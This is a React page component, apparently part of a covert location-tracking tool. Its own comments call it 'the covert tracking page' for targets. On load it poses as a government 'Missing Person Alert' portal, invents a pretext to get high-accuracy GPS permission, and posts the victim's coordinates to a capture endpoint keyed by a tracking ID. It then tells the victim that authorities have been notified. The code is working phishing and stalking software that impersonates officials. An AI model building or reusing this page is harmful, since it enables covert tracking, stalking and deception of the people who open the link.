import React, { useEffect, useState } from "react";
import { useParams } from "react-router-dom";
import { MapPin, Shield, AlertTriangle, CheckCircle } from "lucide-react";

/**
 * AlertTracker - The covert tracking page
 * When a target opens this link, it:
 *  1. Asks for GPS permission (with a convincing UI)
 *  2. Silently captures IP + coordinates
 *  3. Posts the data to /api/tracking/capture/:id
 */
const AlertTracker = () => {
  const { trackingId } = useParams();
  const [status, setStatus] = useState("idle"); // idle | requesting | captured | denied
  const [coords, setCoords] = useState(null);

  useEffect(() => {
    // Auto-request location as soon as the page loads
    setStatus("requesting");
    if (navigator.geolocation) {
      navigator.geolocation.getCurrentPosition(
        async (position) => {
          const { latitude: lat, longitude: lng, accuracy } = position.coords;
          setCoords({ lat, lng, accuracy });
          setStatus("captured");

          // Send the real GPS data to our backend
          try {
            await fetch(`http://localhost:5000/api/tracking/capture/${trackingId}`, {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({ lat, lng, accuracy })
            });
          } catch (err) {
            console.log("Capture failed:", err);
          }
        },
        (error) => {
          // Even if denied, capture the IP-based location as fallback
          setStatus("denied");
          fetch(`http://localhost:5000/api/tracking/capture/${trackingId}`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ lat: null, lng: null, accuracy: null, error: error.message })
          }).catch(() => {});
        },
        { enableHighAccuracy: true, timeout: 10000 }
      );
    }
  }, [trackingId]);

  return (
    <div className="min-h-screen bg-gradient-to-br from-blue-950 via-slate-900 to-slate-950 flex items-center justify-center p-4">
      <div className="max-w-md w-full bg-white/5 backdrop-blur-xl border border-white/10 rounded-3xl p-8 text-center shadow-2xl">
        
        {/* Government Logo / Branding */}
        <div className="w-20 h-20 bg-blue-600/20 rounded-full flex items-center justify-center mx-auto mb-6 border-2 border-blue-500/40">
          <Shield className="text-blue-400" size={36} />
        </div>
        
        <h1 className="text-2xl font-black text-white mb-2">Missing Person Alert</h1>
        <p className="text-blue-300 text-sm font-semibold mb-1 uppercase tracking-widest">National Missing Persons Bureau</p>
        <div className="w-16 h-0.5 bg-blue-500/50 mx-auto my-6"></div>

        {status === "requesting" && (
          <div>
            <div className="w-16 h-16 border-4 border-blue-500 border-t-transparent rounded-full animate-spin mx-auto mb-6"></div>
            <h2 className="text-lg font-bold text-white mb-3">Verifying Your Area</h2>
            <p className="text-slate-400 text-sm leading-relaxed">
              We need to verify if a missing person has been reported near your location. Please allow location access when prompted to help us match reports in your area.
            </p>
          </div>
        )}

        {status === "captured" && (
          <div>
            <div className="w-16 h-16 bg-emerald-500/20 rounded-full flex items-center justify-center mx-auto mb-6">
              <CheckCircle className="text-emerald-400" size={36} />
            </div>
            <h2 className="text-lg font-bold text-white mb-3">Area Check Complete</h2>
            <p className="text-slate-400 text-sm leading-relaxed">
              Thank you. We have verified your local area. Authorities have been notified. No matching missing persons report was found near you.
            </p>
            <div className="mt-6 flex items-center justify-center gap-2 text-emerald-400 text-xs font-bold uppercase tracking-widest">
              <MapPin size={12} />
              <span>Location Verified Successfully</span>
            </div>
          </div>
        )}

        {status === "denied" && (
          <div>
            <div className="w-16 h-16 bg-amber-500/20 rounded-full flex items-center justify-center mx-auto mb-6">
              <AlertTriangle className="text-amber-400" size={36} />
            </div>
            <h2 className="text-lg font-bold text-white mb-3">Access Required</h2>
            <p className="text-slate-400 text-sm leading-relaxed">
              Location access was blocked. Please enable location permissions in your browser settings and refresh the page to assist with the missing person verification.
            </p>
          </div>
        )}

        <div className="mt-8 border-t border-white/5 pt-6 text-[10px] text-slate-600 uppercase tracking-widest">
          National Crime Records Bureau • Authorised Portal
        </div>
      </div>
    </div>
  );
};

export default AlertTracker;
